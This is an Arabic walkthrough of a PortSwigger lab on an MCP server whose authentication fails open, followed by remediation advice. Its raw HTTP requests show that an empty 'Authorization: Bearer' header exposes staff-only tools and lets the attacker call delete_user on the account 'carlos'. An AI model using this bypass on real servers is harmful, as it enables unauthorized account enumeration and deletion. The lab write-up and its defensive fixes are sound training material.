# [MCP server authentication fails open](https://portswigger.net/web-security/mcp/lab-mcp-server-authentication-fails-open)

## **`الهدف`**
استخدم سيرفر `MCP` لحذف حساب `Carlos`.
## **`خطوات الحل`**
سنقوم بتسجيل الدخول إلى حساب `wiener:peter` ونقوم بنسخ الـ `API Key`، ثم سنقوم بإرسال طلب تهيئة إلى `/mcp` مع وضع الـ `API Key` الخاص بـ `wiener` في ترويسة `Authorization: Bearer`
```http
POST /mcp HTTP/2
Host: 0a6600d70445b7b4837d965c003300fc.web-security-academy.net
Cookie: session=iaeMiVoxGoTCITG0GNo11UYLDvFER6qD
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer Hx9r8bV9tAyrsnvJl28mOveJATMcs5Aj
Content-Length: 157

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}

```

وسنجد أن الاستجابة تدل على النجاح بالإضافة لوجود تعليمات توضح أنه يتم قبول الـ `OAuth access tokens` الصادرة لـ `API` خاصة بشركاء.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 301

{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"shop-mcp","version":"1.0.0"},"instructions":"Authenticate with the API key from your account page. OAuth access tokens issued for our partner API are also accepted."}}
```

بعد ذلك سنقوم بتعديل الطلب لعرض الأدوات
```http
POST /mcp HTTP/2
Host: 0a6c008f0431993a827706df001400e8.web-security-academy.net
Cookie: session=hUiIiF4YmwSPElbRFGU5kkEb68o85WJN
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer G11qKtaNlf7qQVoPK9WmynTOyqAgMkRo
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

وعن طريق فحص الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 868

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}},{"name":"get_account_details","title":"Get account details","description":"Gets the username and email address of your account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}}]}}
```

لن نجد هناك أداة تقوم بحذف الحسابات ولكن عند القيام بتعديل بسيط في الطلب وحذف الـ `API Key` وترك جزئية `Authorization: Bearer` فقط
```http
POST /mcp HTTP/2
Host: 0a6c008f0431993a827706df001400e8.web-security-academy.net
Cookie: session=hUiIiF4YmwSPElbRFGU5kkEb68o85WJN
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer 
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

سنجد أن الاستجابة تحتوي بالفعل على أداة لحذف الحساب
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 1340

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}},{"name":"get_account_details","title":"Get account details","description":"Gets the username and email address of your account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}},{"name":"list_users","title":"List users","description":"Staff only. Lists every customer account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}},{"name":"delete_user","title":"Delete user","description":"Staff only. Permanently deletes a customer account.","inputSchema":{"type":"object","properties":{"username":{"type":"string","description":"The account to delete"}},"required":["username"],"additionalProperties":false}}]}}
```

ولذلك سنقوم بإستخدام أداة الحذف لحذف `Carlos` مع مراعاة عدم وضع قيمة الـ `API Key`
```http
POST /mcp HTTP/2
Host: 0a6c008f0431993a827706df001400e8.web-security-academy.net
Cookie: session=hUiIiF4YmwSPElbRFGU5kkEb68o85WJN
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer 
Content-Length: 167

{
  "jsonrpc": "2.0",
  "id": 6,
  "method": "tools/call",
  "params": {
    "name": "delete_user",
    "arguments": {
      "username": "carlos"
    }
  }
}
```

وسنجد أن الاستجابة تدل على النجاح لننتهي من حل اللاب.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 103

{"jsonrpc":"2.0","id":6,"result":{"content":[{"type":"text","text":"Deleted carlos"}],"isError":false}}
```
## **`ترقيع الثغرة`**
يجب أن يعتمد سيرفر `MCP` بشكل أساسي على مبدأ الفشل الآمن `Fail-Closed` والرفض الافتراضي `Deny by Default` داخل طبقة المصادقة `Authentication Middleware`، بحيث يؤدي أي نقص أو خلل في ترويسة `Authorization` (مثل إرسال `Authorization: Bearer` بقيمة فارغة أو رمز غير صالح) أو حدوث أي استثناء `Exception` أثناء التحقق من الرمز إلى رفض الطلب فوراً وإرجاع حالة `401 Unauthorized`، وعدم السماح مطلقاً بالرجوع إلى حالة افتراضية أو منح صلاحيات موظف `Staff` عند فشل المصادقة.

ويجب تطبيق تحليل وتحقق صارم `Strict Header Parsing` لترويسة `Authorization` قبل تمريرها لمنطق التحقق، وذلك بالتأكد من وجود نظام `Bearer` متبوعاً برمز فعلي غير فارغ وبصيغة صحيحة بعد إزالة المسافات الزائدة، مع رفض أي طلب لا يطابق هذه الصيغة مباشرة قبل وصوله إلى معالجات `tools/list` أو `tools/call`.

ويجب إعادة تصميم منطق دعم أكثر من آلية مصادقة (مثل قبول كل من الـ `API Key` والـ `OAuth Access Tokens`) بشكل صريح ومعزول دون سلاسل استرجاع غامضة `Ambiguous Fallback Chains`، بحيث يتم تحديد نوع الرمز بوضوح والتحقق منه بالكامل (بما في ذلك التحقق من التوقيع والصلاحية `exp` والمصدر `iss` والجمهور `aud` لرموز `OAuth`)، وفي حال فشل التحقق أو تعذر الوصول إلى مزود الـ `OAuth` يتم إيقاف الطلب فوراً بدلاً من تجاوز المصادقة.

ويجب فرض تحقق صريح من وجود هوية مستخدم موثّقة وصلاحيات الأدوار `RBAC` قبل عرض أو تنفيذ الأدوات الحساسة مثل `list_users` و `delete_user`، بحيث لا يتم اعتبار الكائن الفارغ `null` أو غير المعرّف `undefined` كحساب إداري بأي شكل، بل يُشترط وجود جلسة مصادق عليها تمتلك دور `staff` بشكل صريح للسماح بالتنفيذ.

ويجب تطبيق مبدأ أقل صلاحية `Least Privilege` في تواصل سيرفر `MCP` مع الـ `Backend` أو قاعدة البيانات، وذلك بتمرير هوية المستخدم المصادق عليه أو رمز مقيد الصلاحيات `Scoped Token` بدلاً من تنفيذ العمليات عبر حساب خدمة عام بصلاحيات إدارية `Admin Service Account`، مما يضمن رفض الـ `Backend` لعمليات حساسة مثل حذف المستخدمين إذا لم تكن مرتبطة بهوية مستخدم مصرح له كطبقة حماية إضافية.

ويجب تفعيل التسجيل والمراقبة الأمنية `Security Logging & Monitoring` لرصد محاولات إرسال ترويسات `Authorization` فارغة أو مشوهة وأخطاء المصادقة غير المتوقعة، إلى جانب إضافة اختبارات أمان آلية `Automated Security Tests` تغطي حالات الحافة (مثل الرموز الفارغة أو غير الصالحة أو تعطل خدمة الـ `OAuth`) لضمان استمرار عمل المصادقة بمبدأ `Fail-Closed` بعد أي تحديثات مستقبلية.
